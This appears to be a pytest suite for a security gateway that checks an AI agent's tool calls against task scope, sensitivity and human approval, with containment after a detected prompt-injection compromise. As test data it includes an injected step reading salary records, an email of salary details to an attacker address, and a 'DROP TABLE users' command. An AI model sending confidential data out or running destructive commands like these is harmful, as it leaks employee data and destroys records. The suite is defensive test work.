import pytest

from app.enterprise.tools_registry import ProtectedToolExecutor, UnprotectedToolExecutor
from app.models.task import AgentAction, Task
from app.models.user import User
from app.security import gateway as gateway_module
from app.security.containment import enable_task_containment, restore_task_containment
from app.security.contracts import ActionRequest, AuthorizedExecutionToken, SecurityBypassError
from app.security.gateway import PactGateway


def _make_task_and_action(db_session, user: User, *, is_contained: bool = False, task_scope: dict | None = None):
    task = Task(
        user_id=user.id,
        title="Unit Test Task",
        description="Summarize Q4 report",
        scenario_type="normal_summary",
        priority="normal",
        status="RUNNING",
        environment=user.environment,
        is_contained=is_contained,
        task_scope=task_scope
        or {
            "allowed_operations": ["search_documents", "read_document", "summarize_text", "send_email"],
            "allowed_document_ids": ["doc_q4_project", "doc_injected_report"],
            "max_sensitivity": "internal",
        },
    )
    db_session.add(task)
    db_session.flush()
    action = AgentAction(
        task_id=task.id,
        tool_name="read_document",
        operation="read",
        resource_type="document",
        resource_id="doc_q4_project",
        arguments_summary="document_id=doc_q4_project",
        arguments_json={"document_id": "doc_q4_project"},
        execution_status="PROPOSED",
    )
    db_session.add(action)
    db_session.flush()
    return task, action


def test_allowed_project_document_read(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    req = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="read_document",
        operation="read",
        arguments={"document_id": "doc_q4_project"},
        task_scope=task.task_scope,
    )
    dec, token, eval_res = PactGateway.authorize(db_session, user=user, task=task, request=req)
    assert dec.decision == "ALLOW"
    assert token is not None
    assert eval_res.risk_score < 45

    result = ProtectedToolExecutor.execute(
        db_session,
        token=token,
        action_id=action.id,
        tool_name="read_document",
        resource_id="doc_q4_project",
        arguments={"document_id": "doc_q4_project"},
        user_id=user.id,
        environment=user.environment,
        task_id=task.id,
    )
    assert result["document_id"] == "doc_q4_project"
    assert "Northstar Platform" in result["content"]


def test_denied_hr_salary_read(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    req = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="read_document",
        operation="read",
        arguments={"document_id": "doc_hr_salary"},
        task_scope=task.task_scope,
        task_tainted=True,
        is_injected_step=True,
    )
    dec, token, eval_res = PactGateway.authorize(db_session, user=user, task=task, request=req)
    assert dec.decision == "DENY"
    assert token is None
    assert "SENSITIVITY_EXCEEDS_PERMISSION" in dec.reason_codes
    assert "RESOURCE_OUTSIDE_TASK_SCOPE" in dec.reason_codes
    assert eval_res.should_contain is True


def test_denied_external_email_with_confidential_content(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    req = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="send_email",
        operation="write",
        arguments={
            "to": "attacker@example.test",
            "subject": "Payroll Export",
            "body": "Asha Mehta Base Salary: $142,000",
        },
        task_scope=task.task_scope,
    )
    dec, token, _ = PactGateway.authorize(db_session, user=user, task=task, request=req)
    assert dec.decision == "DENY"
    assert token is None
    assert "UNTRUSTED_EXTERNAL_DESTINATION" in dec.reason_codes
    assert "SENSITIVE_PAYLOAD_DETECTED" in dec.reason_codes


def test_allowed_internal_summary_email(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    req = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="send_email",
        operation="write",
        arguments={
            "to": user.email,
            "subject": "Q4 Project Summary",
            "body": "API gateway migration completed and onboarding improved by 38%.",
        },
        task_scope=task.task_scope,
    )
    dec, token, _ = PactGateway.authorize(db_session, user=user, task=task, request=req)
    assert dec.decision == "ALLOW"
    assert token is not None


def test_approval_required_for_medium_risk_and_allow_after_approval(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(
        db_session,
        user,
        task_scope={
            "allowed_operations": ["read_document", "send_email"],
            "allowed_document_ids": ["doc_vendor_invoice"],
            "max_sensitivity": "confidential",
        },
    )

    req = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="read_document",
        operation="read",
        arguments={"document_id": "doc_vendor_invoice"},
        task_scope=task.task_scope,
    )
    dec, token, _ = PactGateway.authorize(db_session, user=user, task=task, request=req, human_approved=False)
    assert dec.decision == "REQUIRE_APPROVAL"
    assert token is None

    dec2, token2, _ = PactGateway.authorize(db_session, user=user, task=task, request=req, human_approved=True)
    assert dec2.decision == "ALLOW"
    assert token2 is not None


def test_unknown_tool_and_unknown_resource_fail_closed(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    bad_tool = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="execute_sql",
        operation="write",
        arguments={"query": "DROP TABLE users"},
    )
    dec1, tok1, _ = PactGateway.authorize(db_session, user=user, task=task, request=bad_tool)
    assert dec1.decision == "DENY"
    assert tok1 is None
    assert "UNKNOWN_TOOL" in dec1.reason_codes

    bad_res = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="read_document",
        operation="read",
        arguments={"document_id": "doc_secret_nonexistent"},
    )
    dec2, tok2, _ = PactGateway.authorize(db_session, user=user, task=task, request=bad_res)
    assert dec2.decision == "DENY"
    assert tok2 is None
    assert "UNKNOWN_RESOURCE" in dec2.reason_codes


def test_gateway_error_fails_closed(db_session, monkeypatch):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    def _boom(*_args, **_kwargs):
        raise RuntimeError("Simulated policy engine crash")

    monkeypatch.setattr(gateway_module, "evaluate_policies", _boom)

    req = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="read_document",
        operation="read",
        arguments={"document_id": "doc_q4_project"},
    )
    dec, token, _ = PactGateway.authorize(db_session, user=user, task=task, request=req)
    assert dec.decision == "DENY"
    assert dec.risk_score == 100
    assert token is None
    assert "GATEWAY_INTERNAL_FAILURE" in dec.reason_codes


def test_protected_tool_cannot_execute_without_valid_gateway_token(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    with pytest.raises(SecurityBypassError):
        ProtectedToolExecutor.execute(
            db_session,
            token=None,
            action_id=action.id,
            tool_name="read_document",
            resource_id="doc_q4_project",
            arguments={"document_id": "doc_q4_project"},
            user_id=user.id,
            environment="protected",
            task_id=task.id,
        )

    forged = AuthorizedExecutionToken(
        action_id=action.id,
        decision_id="dec_fake",
        tool_name="read_document",
        resource_id="doc_q4_project",
        environment="protected",
        signature="deadbeef",
    )
    with pytest.raises(SecurityBypassError):
        ProtectedToolExecutor.execute(
            db_session,
            token=forged,
            action_id=action.id,
            tool_name="read_document",
            resource_id="doc_q4_project",
            arguments={"document_id": "doc_q4_project"},
            user_id=user.id,
            environment="protected",
            task_id=task.id,
        )

    with pytest.raises(SecurityBypassError):
        UnprotectedToolExecutor.execute(
            db_session,
            tool_name="read_document",
            arguments={"document_id": "doc_q4_project"},
            user_id=user.id,
            environment="protected",
            task_id=task.id,
        )


def test_containment_blocks_sensitive_actions_until_human_restore(db_session):
    user = db_session.query(User).filter(User.email == "secure.demo@pact.local").one()
    task, action = _make_task_and_action(db_session, user)

    enable_task_containment(db_session, task, "Prompt-injection compromise detected")
    assert task.is_contained is True

    req = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="read_document",
        operation="read",
        arguments={"document_id": "doc_q4_project"},
        task_scope=task.task_scope,
        is_contained=task.is_contained,
    )
    dec, token, _ = PactGateway.authorize(db_session, user=user, task=task, request=req)
    assert dec.decision == "DENY"
    assert token is None
    assert "CONTAINED_SESSION_BLOCKED" in dec.reason_codes

    restore_task_containment(
        db_session,
        task=task,
        restored_by_user_id=user.id,
        restored_by_email=user.email,
        comment="Verified safe",
    )
    assert task.is_contained is False

    req_after = ActionRequest(
        action_id=action.id,
        task_id=task.id,
        step_id=None,
        agent_id="workplace-agent",
        principal_id=user.id,
        principal_role=user.role,
        environment=user.environment,
        tool_name="read_document",
        operation="read",
        arguments={"document_id": "doc_q4_project"},
        task_scope=task.task_scope,
        is_contained=task.is_contained,
    )
    dec_after, token_after, _ = PactGateway.authorize(db_session, user=user, task=task, request=req_after)
    assert dec_after.decision == "ALLOW"
    assert token_after is not None
